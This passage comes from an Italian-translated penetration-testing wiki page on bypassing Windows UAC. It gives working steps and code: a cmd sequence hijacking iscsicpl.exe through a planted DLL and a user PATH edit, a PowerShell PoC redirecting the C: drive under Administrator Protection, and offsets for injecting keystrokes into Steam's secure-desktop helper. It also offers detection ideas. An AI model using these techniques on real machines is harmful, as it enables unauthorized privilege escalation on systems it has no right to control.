Se il rumore è accettabile, uno strumento come [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) può richiedere ripetutamente l'elevazione finché l'utente non l'accetta.

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>Il tuo bypass: metodologia di base per aggirare UAC

Se dai un'occhiata a **UACME** , noterai che **molte tecniche per aggirare UAC sfruttano il DLL hijacking** (spesso facendo sì che un binario con privilegi elevati carichi una DLL controllata dall'attaccante da un percorso scrivibile). [Leggi qui per scoprire come individuare una vulnerabilità di DLL hijacking](../windows-local-privilege-escalation/dll-hijacking/index.html).

1. Individua un binario con **autoelevazione** (verifica che, quando viene eseguito, funzioni con un livello di integrità elevato).
2. Con Procmon, individua gli eventi "**NAME NOT FOUND**" che potrebbero essere vulnerabili al **DLL hijacking**.
3. Probabilmente dovrai **scrivere** la DLL in alcuni **percorsi protetti** (come C:\Windows\System32) in cui non hai i permessi di scrittura. Puoi aggirare il problema usando:
   1. **wusa.exe**: Windows 7, 8 e 8.1. Consente di estrarre il contenuto di un file CAB in percorsi protetti (poiché questo strumento viene eseguito con un livello di integrità elevato).
   2. **IFileOperation**: Windows 10.
4. Prepara uno **script** per copiare la tua DLL nel percorso protetto ed eseguire il binario vulnerabile con autoelevazione.

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>Un'altra tecnica per aggirare UAC

Consiste nel verificare se un **binario con autoelevazione** tenta di **leggere** dal **registro** il **nome/percorso** di un **binario** o di un **comando** da **eseguire** (è più interessante se il binario cerca queste informazioni in **HKCU**).

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>Bypass di UAC tramite `SysWOW64\iscsicpl.exe` e DLL hijacking nel `PATH` utente

Il file a 32 bit `C:\Windows\SysWOW64\iscsicpl.exe` è un binario con **autoelevazione** che può essere sfruttato per caricare `iscsiexe.dll` in base all'ordine di ricerca. Se riesci a inserire una `iscsiexe.dll` malevola in una cartella **scrivibile dall'utente** e poi modificare il `PATH` dell'utente corrente (ad esempio tramite `HKCU\Environment\Path`) in modo che venga cercata quella cartella, Windows potrebbe caricare la DLL dell'attaccante nel processo elevato `iscsicpl.exe` **senza mostrare una richiesta UAC**.<sup>[[1]](#references)[[6]](#references)</sup>

Note pratiche:
- È utile quando l'utente corrente appartiene a **Administrators** ma opera con **integrità media** a causa di UAC.
- La copia in **SysWOW64** è quella rilevante per questo bypass. Considera la copia in **System32** come un binario distinto e verifica il comportamento separatamente.
- La tecnica combina **elevazione automatica** e **dirottamento dell'ordine di ricerca delle DLL**; per verificare il caricamento della DLL mancante è quindi utile lo stesso flusso di lavoro con ProcMon usato per altri bypass di UAC.

Flusso minimo:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

Idee per il rilevamento:
- Genera un avviso per `reg add` / scritture nel registro in `HKCU\Environment\Path` seguite immediatamente dall'esecuzione di `C:\Windows\SysWOW64\iscsicpl.exe`.
- Cerca `iscsiexe.dll` in percorsi **controllati dall'utente** , come `%TEMP%` o `%LOCALAPPDATA%\Microsoft\WindowsApps`.
- Correla l'avvio di `iscsicpl.exe` con processi figlio imprevisti o caricamenti di DLL al di fuori delle normali directory di Windows.

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>Ricerche più recenti da esaminare separatamente

Alcune catene successive al 2024 non assomigliano più ai classici dirottamenti del registro `HKCU\Software\Classes`. Per esempio, il poisoning della cache del contesto di attivazione può concatenare una **rimappatura dell'unità** e un **reindirizzamento delle DLL** per passare da un'integrità media a una elevata tramite interfacce utente attendibili o binari con elevazione automatica, come `ctfmon.exe`, e obiettivi successivi come `fodhelper.exe`. Invece di duplicare qui il corposo PoC, consulta gli esempi compatti di payload in:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Administrator Protection (anteprima): dirottamento della lettera di unità tramite mappa dei dispositivi DOS per sessione di accesso

> [!NOTE]
> Ad agosto 2026, Microsoft descrive ancora Administrator Protection come un'**anteprima Insider**: la distribuzione di ottobre 2025 è stata annullata e la funzionalità è prevista per una data successiva. Prima di testare queste catene, verifica che **Modalità Approvazione amministratore con protezione Amministratore** sia effettivamente abilitata e che il dispositivo sia stato riavviato; la sola stringa di versione standard 25H2 non dimostra che la funzionalità sia attiva.<sup>[[10]](#references)</sup>

Per la superficie di attacco completa di `RAiLaunchAdminProcess` / UIAccess nelle build di anteprima di Windows 11 25H2, consulta la pagina dedicata:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2 «Administrator Protection» usa token shadow-admin con mappe `\Sessions\0\DosDevices/<LUID>` per sessione. La directory viene creata su richiesta da `SeGetTokenDeviceMap` alla prima risoluzione di `\??`. Se l'aggressore impersona il token shadow-admin solo a **SecurityIdentification**, la directory viene creata con l'aggressore come **proprietario** (eredita `CREATOR OWNER`), consentendo collegamenti alle lettere di unità che hanno precedenza su `\GLOBAL??`.<sup>[[7]](#references)</sup>

**Passaggi:**

1. Da una sessione con privilegi limitati, chiama `RAiProcessRunOnce` per avviare un `runonce.exe` shadow-admin senza prompt.
2. Duplica il suo token primario come token di **identificazione** e impersonalo mentre apri `\??` per forzare la creazione di `\Sessions\0\DosDevices/<LUID>` con l'aggressore come proprietario.
3. Crea lì un collegamento simbolico `C:` che punti a un archivio controllato dall'aggressore; i successivi accessi al file system in quella sessione risolveranno `C:` nel percorso dell'aggressore, consentendo il dirottamento di DLL o file senza prompt.

**PoC PowerShell (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

Negli host di anteprima, Administrator Protection registra approvazioni e insuccessi come eventi ETW **15031** e **15032** nel provider `Microsoft-Windows-LUA`. Gli eventi includono il SID del richiedente, il percorso dell'applicazione, l'esito, l'account amministratore gestito e il metodo di autenticazione, quindi i tentativi ripetuti di sfruttamento o i tentativi falliti di interazione con l'interfaccia non sono privi di telemetria.<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>Input del desktop sicuro inoltrato tramite un ring di memoria condivisa scrivibile

Un helper del desktop sicuro può compromettere la richiesta UAC se un utente con integrità media può scrivere nell'IPC di input. Nel design di Steam descritto, `IClientSecureDesktop::BStartStreaming` avvia `secure_desktop_capture.exe` come SYSTEM in `winsta0\winlogon`. Espone `Global\SecureDesktopInput_mem-IPCWrapper` con accesso `GENERIC_ALL` per l'utente; l'helper consuma le voci del ring e chiama `SendInput` sul desktop sicuro. Questo è distinto da UIAccess o dalla modifica di `PromptOnSecureDesktop`: l'input viene inoltrato da un processo già in esecuzione in quel contesto. Vedi l'[inizializzazione dell'IPC del servizio](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) per sapere come il client raggiunge questo gestore. <sup>[[15]](#references)[[16]](#references)</sup>

Il ring ha 128 slot da 173 byte. I contatori di scrittura e lettura si trovano a `0x414` e `0x418`, mentre lo slot `N` si trova a `0x41c + 173*N`. Imposta il primo byte dello slot a `0` per il testo in chiaro, copia subito dopo una `INPUT` Windows da 40 byte, quindi incrementa il contatore di scrittura. Per un amministratore con integrità media davanti a una richiesta di consenso, una pressione e un rilascio del tasto `Y` possono attivare il controllo UAC affermativo dopo l'avvio di un eseguibile che richiede l'elevazione; non possono rispondere a una richiesta di credenziali per un utente standard. **Il passaggio del consenso resta necessario**: l'helper inoltra l'input solo dopo che l'utente ha approvato la richiesta `InputEnabled` per il periodo di autorizzazione corrente di 90 giorni. Una mappatura leggibile/scrivibile, da sola, non dimostra che l'input raggiunga la richiesta; confronta il contatore di lettura prima e dopo un test controllato. <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Documentazione Microsoft – Funzionamento del Controllo dell'account utente](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – Raccolta di tecniche di bypass UAC](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – Scanner di compatibilità e launcher per il bypass UAC](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI usa l'IA per generare backdoor PowerShell](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operazione TrueChaos: sfruttamento di una vulnerabilità zero-day contro obiettivi governativi del Sud-est asiatico](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Elusione di Windows Administrator Protection](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – Bypass UAC tramite l'attività SilentCleanup](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – Bypass di UnifiedConsent, TabTip e Narrator Always Notify](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – Protezione amministratore](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – Chiamare server RPC Windows locali da .NET](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte potenzia CoolClient con un rootkit firmato per il kernel di Windows](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: un trojan per Windows completamente invisibile, progettato per spiare, rubare e terrorizzare](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – Manovrare la valvola](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – Proof of concept di Manovrare la valvola](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [PoC originale di bypass UAC di QuickAssist](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [criterio BrowserExecutableFolder di Microsoft Edge WebView2](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – Bypass della protezione amministratore tramite abuso dell’accesso UI](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
